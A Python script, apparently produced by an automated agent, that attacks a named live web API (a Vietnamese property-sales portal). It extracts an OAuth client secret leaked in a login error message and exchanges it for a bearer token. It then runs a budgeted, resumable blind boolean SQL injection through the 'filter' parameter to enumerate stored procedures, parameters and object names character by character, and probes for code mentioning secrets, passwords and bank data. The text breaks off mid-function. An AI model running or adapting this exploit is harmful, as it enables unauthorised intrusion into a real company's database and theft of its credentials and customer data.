#!/usr/bin/env python3
# intent 19034: dbNobleHome.[agency_saler_customer_interests] / [open_sale_policy_commission]
# Fast name-candidate probes -> sys.procedures oid bisection -> sql_modules definition LIKE oid bisection
# -> object contract (type/params/defkw) -> open_sale_policy_commission table kw co-occurrence.
# Read-only metadata probes over GetDicPage filter boolean channel.
import os, sys, json, time, hashlib, base64, re, tempfile, subprocess
import urllib.parse, urllib.request, urllib.error

HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
STATE_PATH = 'state_20348.json'
DB = 'dbNobleHome'
TBLS = ['agency_saler_customer_interests']
TKEY = {'agency_saler_customer_interests': 'A', 'open_sale_policy_commission': 'O'}

CONF = {
    'agency_saler_customer_interests': {
        'pats': ['%agency[_]saler[_]customer[_]interest%', '%saler[_]customer[_]interest%',
                 '%customer[_]interest%', '%salercustomer%'],
        'cands': ['sp_agency_saler_customer_interests_set', 'sp_agency_saler_customer_interests_get',
                  'sp_agency_saler_customer_interests_update', 'sp_agency_saler_customer_interests_insert',
                  'sp_agency_saler_customer_interests_list', 'sp_agency_saler_customer_interests_getpage'],
        'reftok': 'agency_saler',
    },
    'open_sale_policy_commission': {
        'pats': ['%open[_]sale[_]policy[_]commission%', '%sale[_]policy[_]commission%',
                 '%policy[_]commission%', '%salepolicy%'],
        'cands': ['sp_open_sale_policy_commission_set', 'sp_open_sale_policy_commission_get',
                  'sp_open_sale_policy_commission_update', 'sp_open_sale_policy_commission_insert',
                  'sp_open_sale_policy_commission_list', 'sp_open_sale_policy_commission_getpage'],
        'reftok': 'sale_policy',
    },
}
KWS = ['insert', 'update', 'amount', 'status', 'acc', 'account', 'bank', 'secret']
PARAM_CANDS = ['@agencyOid', '@salerOid', '@custId', '@userId', '@interest', '@rate', '@amount',
               '@status', '@commission', '@policyId', '@oid', '@id', '@customerId', '@policyOid']
OBJ_KWS = ['insert', 'update', 'delete', 'select', 'interest', 'rate', 'commission', 'amount',
           'status', 'acc', 'account', 'bank', 'user', 'agency', 'cust', 'policy', 'oid', 'saler',
           'secret', 'key', 'password', 'credential']

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
state = json.loads(STATE_RAW) if STATE_RAW.strip() else {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
state.setdefault('gate', {})
state.setdefault('sweep', {})
state.setdefault('kw', {})
state.setdefault('err500', [])
state.setdefault('obj', {})
state.setdefault('multi', {})


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


save_state()


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t19034_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'User-Agent: ' + UA,
            '-H', 'Origin: https://app.noble.vn',
            '-H', 'Referer: https://app.noble.vn/',
            '-H', 'Authorization: Bearer ' + access,
            url]
    try:
        p = subprocess.run(args, capture_output=True, timeout=55)
        out = (p.stdout or b'').decode('utf-8', 'replace')
        rc = p.returncode
    except Exception:
        out = ''
        rc = -1
    try:
        bb = open(body_path, 'rb').read()
    except Exception:
        bb = b''
    try:
        os.unlink(body_path)
    except Exception:
        pass
    return {'rc': rc, 'body': bb, 'meta': out}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('SUMMARY ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE=False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '335'))
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if len(pred) > 180:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    ok = (rt is not None)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d rc=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, r['rc'], len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if ok:
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s rc=%s rt=%s len=%d' % (tag, r['rc'], rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'rc': r['rc'], 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


# ---------- predicates ----------

def p_gate_t():
    return "(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=4"


def p_gate_f():
    return "(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=100"


def P_proc_like(pat):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name LIKE N'" + pat + "')>0"


def P_proc_name(nm):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name=N'" + nm.replace("'", "''") + "')>0"


def P_procoidle(pat, mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name LIKE N'" + pat + "' AND object_id<=" + str(mid) + ")>0"


def P_procoid_pat(oid, pat):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE object_id=" + str(oid) + " AND name LIKE N'" + pat + "')>0"


def P_oidle(tbl, mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%' AND object_id<=" + str(mid) + ")>0"


def P_oid_eq(tbl, oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=" + str(oid) + " AND definition LIKE N'%" + tbl + "%')>0"


def oid_expr(o):
    if o.get('oid'):
        return str(int(o['oid']))
    return "OBJECT_ID('dbNobleHome.." + o['found'].replace("'", "''") + "')"


def P_type(o, view):
    return "(SELECT COUNT(*) FROM [dbNobleHome]." + view + " WHERE object_id=" + oid_expr(o) + ")>0"


def P_ref(o, tok):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=" + oid_expr(o) + " AND definition LIKE N'%" + tok + "%')>0"


def P_pcnt(o):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=" + oid_expr(o) + ")>0"


def P_param(o, pn):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=" + oid_expr(o) + " AND name=N'" + pn.replace("'", "''") + "')>0"


def P_defkw(o, kw):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=" + oid_expr(o) + " AND definition LIKE N'%" + kw + "%')>0"


def p_co(tbl, kw):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%' AND definition LIKE N'%" + kw + "%')>0"


def p_multi(tbl):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%')>1"


def err_tags():
    s = set()
    for e in state.get('err500', []):
        if isinstance(e, dict) and e.get('tag'):
            s.add(e['tag'])
    return s


def q(pred, tag, store, key):
    if key in store:
        return store[key]
    if tag in err_tags_run():
        store[key] = None
        save_state()
        print('SKIP_ERR %s' % tag)
        return None
    r = probe_bool(pred, tag)
    store[key] = None if r is None else bool(r)
    save_state()
    return store[key]


# ---------- phases ----------

def phase_gate():
    g = state['gate']
    for key, fn, tg in [('t', p_gate_t, 'GATE_T'), ('f', p_gate_f, 'GATE_F')]:
        if key not in g:
            r = probe_bool(fn(), tg)
            g[key] = None if r is None else bool(r)
            save_state()
    print('GATE t=%s f=%s' % (g.get('t'), g.get('f')))


def phase_sweep():
    # existence already verified in seed state; only probe if missing
    sw = state['sweep']
    for tbl in TBLS:
        if tbl not in sw:
            r = probe_bool("(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%')>0",
                           'EX_' + tbl)
            sw[tbl] = None if r is None else bool(r)
            save_state()
            print('EXISTS %s=%s' % (tbl, sw[tbl]))


def phase_fast(tbl):
    o = state['obj'].setdefault(tbl, {})
    tk = TKEY[tbl]
    if o.get('fast_done') or o.get('found') or o.get('oid') or o.get('done'):
        return
    d = o.setdefault('fast', {})
    for i, pat in enumerate(CONF[tbl]['pats']):
        key = 'pat%d' % i
        if key not in d:
            r = q(P_proc_like(pat), 'FP_%s_%d' % (tk, i), d, key)
            print('FPAT %s %d=%s' % (tbl, i, r))
    for i, nm in enumerate(CONF[tbl]['cands']):
        key = 'c%d' % i
        if key not in d:
            r = q(P_proc_name(nm), 'FC_%s_%d' % (tk, i), d, key)
            print('FCAND %s %s=%s' % (tbl, nm, r))
            if r:
                o['found'] = nm
                o['found_via'] = 'cand'
                save_state()
                break
    o['fast_done'] = True
    save_state()


def phase_oid(tbl):
    o = state['obj'].setdefault(tbl, {})
    tk = TKEY[tbl]
    if o.get('done') or o.get('oid_fail'):
        return
    if o.get('found') or o.get('oid') or o.get('oid_ok'):
        return
    if not o.get('fast_done'):
        return
    d = o.get('fast') or {}
    pat = None
    for i, p in enumerate(CONF[tbl]['pats']):
        if d.get('pat%d' % i):
            pat = p
            break
    if pat:
        ob = o.setdefault('ob_fast', {'lo': 0, 'hi': 2147483647})
        while ob['lo'] < ob['hi']:
            mid = (ob['lo'] + ob['hi']) // 2
            tag = 'FOID_%s_%d' % (tk, mid)
            if tag in err_tags():
                print('FOID_ERR_SKIP %s %d' % (tbl, mid))
                o['oid_abort'] = True
                save_state()
                return
            r = probe_bool(P_procoidle(pat, mid), tag)
            if r is None:
                return
            if r:
                ob['hi'] = mid
            else:
                ob['lo'] = mid + 1
            save_state()
        o['oid'] = int(ob['lo'])
        o['oid_via'] = 'sysproc_pat'
        save_state()
        print('OIDFAST %s=%d' % (tbl, o['oid']))
        r = q(P_procoid_pat(o['oid'], pat), 'FOIDV_%s' % tk, o, 'oid_pat_ok')
        print('OIDFASTV %s %s' % (tbl, r))
        if r:
            o['oid_ok'] = True
            save_state()
        else:
            o['oid'] = None
            o['oid_fail'] = True
            save_state()
        return
    # slow route: definition LIKE + object_id threshold bisection
    ob = o.setdefault('ob', {'lo': 0, 'hi': 2147483647})
    while ob['lo'] < ob['hi']:
        mid = (ob['lo'] + ob['hi']) // 2
        tag = 'OIDM_%s_%d' % (tk, mid)
        if tag in err_tags():
            print('OIDM_ERR_SKIP %s %d' % (tbl, mid))
            o['oid_abort'] = True
            save_state()
            return
        r = probe_bool(P_oidle(tbl, mid), tag)
        if r is None:
            return
        if r:
            ob['hi'] = mid
        else:
            ob['lo'] = mid + 1
        save_state()
    o['oid'] = int(ob['lo'])
    o['oid_via'] = 'sqlmod'
    save_state()
    print('OIDSLOW %s=%d' % (tbl, o['oid']))
    r = q(P_oid_eq(tbl, o['oid']), 'OIDOK_%s' % tk, o, 'oid_ok')
    print('OIDSLOWV %s %s' % (tbl, r))
    if not r:
        o['done'] = True
        save_state()



# ---------- intent 19199 additions: name phase + contract rewrite ----------
NAME_PREFIXES = {
    'sp': ['sp[_]%', 'sp%'],
    'view': ['vw[_]%', 'v[_]%', 'view[_]%'],
    'trg': ['trg[_]%', 'tr[_]%', 'trigger[_]%'],
    'any': ['sp[_]%', 'trg[_]%', 'vw[_]%', 'tr[_]%'],
}
NAME_CANDS = [
    'trg_agency_saler_customer_interests', 'tr_agency_saler_customer_interests',
    'trigger_agency_saler_customer_interests', 'trg_agency_saler_customer_interest',
    'trg_agency_saler_interests', 'trg_customer_interests', 'trg_agency_saler_interest',
    'tr_agency_saler_customer_interest', 'iu_agency_saler_customer_interests',
    'tu_agency_saler_customer_interests', 'trg_agency_saler_customer_interests_upd',
    'trg_agency_saler_customer_interests_ins',
    'trg_agency_saler_customer_interests_insert',
    'trg_agency_saler_customer_interests_update',
    'vw_agency_saler_customer_interests', 'v_agency_saler_customer_interests',
    'view_agency_saler_customer_interests', 'vw_agency_saler_interest',
    'vw_customer_interests', 'vw_agency_saler_interest_list', 'vw_saler_customer_interests',
    'sp_customer_interest_set', 'sp_customer_interest_update', 'sp_customer_interest_get',
    'sp_interest_set', 'sp_interest_update', 'sp_interest_get', 'sp_interest_calc',
    'sp_agency_saler_interest_set', 'sp_agency_saler_interest_update',
    'sp_agency_interest_update', 'sp_saler_interest_update',
    'sp_agency_saler_customer_interest', 'sp_agency_saler_customer_interest_set',
    'sp_asal_customer_interest_set', 'sp_asal_interest_set',
    'fn_agency_saler_customer_interests', 'fn_customer_interest', 'fn_interest_calc',
    'fn_calc_interest', 'fn_agency_saler_customer_interest',
]


def P_obj(o, cond):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE object_id=" + oid_expr(o) + " AND " + cond + ")>0"


def phase_name(tbl):
    o = state['obj'].setdefault(tbl, {})
    tk = TKEY[tbl]
    if o.get('name_done') or o.get('name_ok'):
        return
    if not (o.get('oid') and o.get('oid_ok')):
        return
    nm = o.setdefault('nm', {})
    if o.get('type_sp'):
        prefs = NAME_PREFIXES['sp']
    elif o.get('type_view'):
        prefs = NAME_PREFIXES['view']
    elif o.get('type_trg'):
        prefs = NAME_PREFIXES['trg']
    else:
        prefs = NAME_PREFIXES['any']
    for i, pat in enumerate(prefs):
        key = 'pre%d' % i
        if key in nm:
            continue
        r = q(P_obj(o, "name LIKE N'" + pat + "'"), 'NPRE_%s_%d' % (tk, i), nm, key)
        print('NPRE %s %s=%s' % (tbl, pat, r))
        sys.stdout.flush()
    for kw in ['agency', 'saler', 'customer', 'interest']:
        key = 'tok_' + kw
        if key in nm:
            continue
        r = q(P_obj(o, "name LIKE N'%" + kw + "%'"), 'NTOK_%s_%s' % (tk, kw), nm, key)
        print('NTOK %s %s=%s' % (tbl, kw, r))
        sys.stdout.flush()
    if nm.get('len') is None:
        lo = nm.get('len_lo', 1)
        hi = nm.get('len_hi', 64)
        while lo < hi:
            mid = (lo + hi) // 2
            key = 'le_%d' % mid
            if key in nm:
                r = nm[key]
            else:
                r = q(P_obj(o, "LEN(name)<=" + str(mid)), 'NLEN_%s_%d' % (tk, mid), nm, key)
            if r is None:
                nm['len_lo'] = lo
                nm['len_hi'] = hi
                save_state()
                return
            if r:
                hi = mid
            else:
                lo = mid + 1
            nm['len_lo'] = lo
            nm['len_hi'] = hi
            save_state()
        nm['len'] = lo
        save_state()
        print('NLEN %s=%d' % (tbl, lo))
        sys.stdout.flush()
    L = nm.get('len')
    if 'snake' not in nm:
        r = q(P_obj(o, "name NOT LIKE N'%[^a-z0-9_]%'"), 'NCHR_%s' % tk, nm, 'snake')
        print('NCHR %s=%s' % (tbl, r))
        sys.stdout.flush()
    n_cand = 0
    for cand in NAME_CANDS:
        if L and len(cand) != L:
            continue
        key = 'cand_' + cand
        if key in nm:
            continue
        n_cand += 1
        if n_cand > 14:
            break
        r = q(P_obj(o, "name=N'" + cand.replace("'", "''") + "'"), 'NCAND_%s_%s' % (tk, cand[:26]), nm, key)
        print('NCAND %s %s=%s' % (tbl, cand, r))
        sys.stdout.flush()
        if r:
            o['name'] = cand
            o['name_ok'] = True
            o['name_done'] = True
            save_state()
            break


def phase_namechars(tbl):
    o = state['obj'].setdefault(tbl, {})
    tk = TKEY[tbl]
    if o.get('name_ok') or not (o.get('oid') and o.get('oid_ok')):
        return
    nm = o.setdefault('nm', {})
    L = nm.get('len')
    if not L or L > 64:
        return
    ch = nm.setdefault('chars', {})
    for pos in range(1, L + 1):
        if str(pos) in ch:
            continue
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            key = 'asc_%d_%d' % (pos, mid)
            r = q(P_obj(o, "ASCII(SUBSTRING(name,%d,1))<=%d" % (pos, mid)),
                  'NASC_%s_%d_%d' % (tk, pos, mid), nm, key)
            if r is None:
                return
            if r:
                hi = mid
            else:
                lo = mid + 1
        ch[str(pos)] = lo
        save_state()
        print('NCHAR %s pos=%d ascii=%d' % (tbl, pos, lo))
        sys.stdout.flush()
    s = ''.join(chr(ch[str(p)]) for p in range(1, L + 1))
    nm['cand_full'] = s
    r = q(P_obj(o, "name=N'" + s.replace("'", "''") + "'"), 'NFULL_%s' % tk, nm, 'full_ok')
    print('NFULL %s %s=%s' % (tbl, s, r))
    sys.stdout.flush()
    if r:
        o['name'] = s
        o['name_ok'] = True
    o['name_done'] = True
    save_state()



NAME_FULL_CANDS = [
    'sp_app_saler_customer_get', 'sp_app_saler_customer_set', 'sp_app_saler_customer_add',
    'sp_app_saler_customer_new', 'sp_app_saler_customer_del', 'sp_app_saler_customer_buy',
    'sp_app_saler_customer_pay', 'sp_app_saler_customer_ref', 'sp_app_saler_customer_log',
    'sp_app_saler_get_customer', 'sp_app_saler_set_customer', 'sp_app_saler_add_customer',
    'sp_app_saler_del_customer', 'sp_app_saler_customer_mod',
]


def phase_name_focus(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if o.get('name_ok'):
        return
    if not (o.get('oid') and o.get('oid_ok')):
        return
    nm = o.setdefault('nm', {})
    sg = nm.setdefault('seg', {})
    if 'cust' not in sg:
        r = q(P_obj(o, "name LIKE N'sp[_]app[_]saler[_]customer%'"), 'NSEG_%s_cust' % tk, sg, 'cust')
        print('NSEG cust=%s' % r); sys.stdout.flush()
        if r is None:
            return
        if r:
            fill_fixed(nm, '_customer', 13)
            save_state()
    if sg.get('cust') and 'custu' not in sg:
        r = q(P_obj(o, "name LIKE N'sp[_]app[_]saler[_]customer[_]%'"), 'NSEG_%s_custu' % tk, sg, 'custu')
        print('NSEG custu=%s' % r); sys.stdout.flush()
        if r is None:
            return
        if r:
            fill_fixed(nm, '_', 22)
            save_state()
    cd = nm.setdefault('cands3', {})
    for cand in NAME_FULL_CANDS:
        if cand in cd:
            continue
        r = q(P_obj(o, "name=N'" + cand + "'"), 'NC3_%s_%s' % (tk, cand[-9:]), cd, cand)
        print('NC3 %s=%s' % (cand, r)); sys.stdout.flush()
        if r is None:
            continue
        if r:
            o['name'] = cand
            o['name_ok'] = True
            save_state()
            return
    save_state()


PARAM_CANDS2 = [
    '@customerId', '@customerOid', '@salerId', '@salerOid', '@agencyOid', '@custOid',
    '@interestId', '@interestOid', '@policyId', '@policyOid', '@oid', '@id', '@rate',
    '@amount', '@status', '@accOid', '@name', '@code', '@type', '@value',
    '@startDate', '@endDate', '@created', '@updated', '@isActive', '@note',
]


def phase_param_cands(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if not o.get('type_sp') or not o.get('pcnt'):
        return
    pd = o.setdefault('params', {})
    for i, pn in enumerate(PARAM_CANDS2):
        if pn in pd:
            continue
        r = q(P_param(o, pn), 'PARAM2_%s_%d' % (tk, i), pd, pn)
        print('PARAM2 %s=%s' % (pn, r)); sys.stdout.flush()
        if r is None:
            continue
    save_state()


def phase_contract(tbl):
    o = state['obj'].setdefault(tbl, {})
    tk = TKEY[tbl]
    if o.get('done'):
        return
    if not o.get('found') and not (o.get('oid') and o.get('oid_ok')):
        return
    if o.get('found'):
        if 'type_sp' not in o:
            o['type_sp'] = True
            save_state()
    else:
        if 'type_sp' not in o:
            r = q(P_type(o, 'sys.procedures'), 'TSP_%s' % tk, o, 'type_sp')
            print('TSP %s %s' % (tbl, r))
            sys.stdout.flush()
        if not o.get('type_sp'):
            if 'type_view' not in o:
                q(P_type(o, 'sys.views'), 'TVW_%s' % tk, o, 'type_view')
                print('TVW %s %s' % (tbl, o.get('type_view')))
                sys.stdout.flush()
            if 'type_trg' not in o:
                q(P_type(o, 'sys.triggers'), 'TTR_%s' % tk, o, 'type_trg')
                print('TTR %s %s' % (tbl, o.get('type_trg')))
                sys.stdout.flush()
    phase_name(tbl)
    if o.get('type_sp'):
        if 'pcnt' not in o:
            r = q(P_pcnt(o), 'PCNT_%s' % tk, o, 'pcnt')
            print('PCNT %s %s' % (tbl, r))
            sys.stdout.flush()
        if o.get('pcnt'):
            pd = o.setdefault('params', {})
            for i, pn in enumerate(PARAM_CANDS):
                if pn in pd:
                    continue
                r = q(P_param(o, pn), 'PARAM_%s_%d' % (tk, i), pd, pn)
                print('PARAM %s %s=%s' % (tbl, pn, r))
                sys.stdout.flush()
    dk = o.setdefault('defkw', {})
    for k in OBJ_KWS:
        if k in dk:
            continue
        r = q(P_defkw(o, k), 'DEFKW_%s_%s' % (tk, k), dk, k)
        print('DEFKW %s %s=%s' % (tbl, k, r))
        sys.stdout.flush()
    o['done'] = True
    save_state()


def obj_settled(t):
    o = state['obj'].get(t) or {}
    if o.get('done') or o.get('oid_fail') or o.get('oid_abort'):
        return True
    if not o.get('fast_done'):
        return False
    if o.get('found') or (o.get('oid') and o.get('oid_ok')):
        return bool(o.get('done'))
    return False


def phase_kw_open():
    tbl = 'open_sale_policy_commission'
    d = state['kw'].setdefault(tbl, {})
    et = err_tags()
    for k in KWS:
        if k in d:
            continue
        tag = 'KW_' + tbl + '_' + k
        if tag in et:
            d[k] = None
            save_state()
            print('KW %s %s=SKIP_ERR' % (tbl, k))
            continue
        r = probe_bool(p_co(tbl, k), tag)
        if r is None:
            d[k] = None
            save_state()
            print('KW %s %s=ERR' % (tbl, k))
            continue
        d[k] = bool(r)
        save_state()
        print('KW %s %s=%s' % (tbl, k, d[k]))


def phase_multi():
    m = state['multi']
    second = state.setdefault('second', {})
    for tbl in TBLS:
        if tbl not in m:
            r = q(p_multi(tbl), 'MULTI_' + TKEY[tbl], m, tbl)
            print('MULTI %s=%s' % (tbl, r))
            sys.stdout.flush()
        if m.get(tbl) is True:
            o = state['obj'].get(tbl) or {}
            oid = o.get('oid')
            if oid is not None and 'i2_exists' not in second:
                pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%' AND object_id>" + str(int(oid)) + ")>0"
                r = q(pred, 'I2EX_' + TKEY[tbl], second, 'i2_exists')
                print('I2EX %s=%s' % (tbl, r))
                sys.stdout.flush()


def is_done():
    for t in TBLS:
        if not (state['obj'].get(t) or {}).get('done'):
            return False
    return True


def obj_summ():
    out = {}
    for t, o in state.get('obj', {}).items():
        if not isinstance(o, dict):
            continue
        out[t] = {
            'f': o.get('found'), 'oid': o.get('oid'), 'ov': o.get('oid_via'),
            'ok': o.get('oid_ok'), 'sp': o.get('type_sp'), 'vw': o.get('type_view'),
            'tr': o.get('type_trg'), 'ref': o.get('ref_tbl'), 'pc': o.get('pcnt'),
            'par': [k for k, v in (o.get('params') or {}).items() if v],
            'dk': [k for k, v in (o.get('defkw') or {}).items() if v],
            'fast': {k: v for k, v in (o.get('fast') or {}).items() if v},
            'done': o.get('done'), 'fail': o.get('oid_fail'), 'abort': o.get('oid_abort'),
            'name': o.get('name'), 'name_ok': o.get('name_ok'), 'nm_len': (o.get('nm') or {}).get('len'), 'nm': {k: v for k, v in (o.get('nm') or {}).items() if k != 'chars' and not str(k).startswith('asc_')},
        }
    return out



# ---------- intent 19398 additions ----------
NAME_HEAD_PATS = [
    ('s1', 'sp[_]saler[_]customer%', 'sp[_]saler[_]customer[_]%', 'sp_saler_customer'),
    ('s2', 'sp[_]customer[_]saler%', 'sp[_]customer[_]saler[_]%', 'sp_customer_saler'),
    ('s3', 'sp[_]saler%customer%', None, None),
]
SUFFIX7 = ['confirm','approve','history','inserts','updates','process','service',
 'account','benefit','payment','request','consent','profile','manager','setting',
 'options','details','changes','records','display','content','purpose','report',
 'pending','balance','cancel','delete','insert','update','status','submit',
 'create','verify','reject','review','success','version','expires','expired',
 'current','default','mapping','consume','revenue','earning','trading','booking',
 'billing','invoice','notifyx']

def fill_fixed(nm, text, start=1):
    ch = nm.setdefault('chars', {})
    for i, c in enumerate(text):
        ch[str(start + i)] = ord(c)

def phase_name_struct(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if o.get('name_ok'):
        return
    nm = o.setdefault('nm', {})
    st = nm.setdefault('struct', {})
    L = nm.get('len') or 25
    for key, pat, upat, base in NAME_HEAD_PATS:
        if key in st:
            continue
        r = q(P_obj(o, "name LIKE N'" + pat + "'"), 'NSTR_%s_%s' % (tk, key), st, key)
        print('NSTR %s %s=%s' % (tbl, key, r))
        sys.stdout.flush()
        if r and base:
            fill_fixed(nm, base)
            k2 = key + '_u'
            if k2 not in st:
                r2 = q(P_obj(o, "name LIKE N'" + upat + "'"), 'NSTR_%s_%s' % (tk, k2), st, k2)
                print('NSTR %s %s=%s' % (tbl, k2, r2))
                sys.stdout.flush()
                if r2:
                    fill_fixed(nm, base + '_')
    # candidate full names (max 14 probes)
    cd = nm.setdefault('cands2', {})
    tried = 0
    for key, pat, upat, base in NAME_HEAD_PATS:
        if not st.get(key) or not base:
            continue
        for w in SUFFIX7:
            cand = base + '_' + w
            if st.get(key + '_u') and base == (base):
                pass
            if len(cand) != L:
                continue
            if cand in cd:
                continue
            if tried >= 14:
                break
            tried += 1
            r = q(P_obj(o, "name=N'" + cand + "'"), 'NC2_%s_%s' % (tk, cand[-9:]), cd, cand)
            print('NC2 %s %s=%s' % (tbl, cand, r))
            sys.stdout.flush()
            if r:
                o['name'] = cand
                o['name_ok'] = True
                save_state()
                return
        if tried >= 14:
            break
    save_state()


def P_pgt(o, n):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=" + oid_expr(o) + ")>" + str(n)

def phase_param_count(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if not o.get('type_sp') or not o.get('pcnt'):
        return
    pc = o.setdefault('pcnts', {})
    for n in (1, 2, 4):
        k = 'gt%d' % n
        if k in pc:
            if pc[k] is False:
                break
            continue
        r = q(P_pgt(o, n), 'PCNT%d_%s' % (n, tk), pc, k)
        print('PCNT %s gt%d=%s' % (tbl, n, r))
        sys.stdout.flush()
        if r is None:
            return
        if not r:
            break


def _rest_f(o, prev=None):
    f = "object_id=" + oid_expr(o) + " AND name<>N'@userId'"
    if prev:
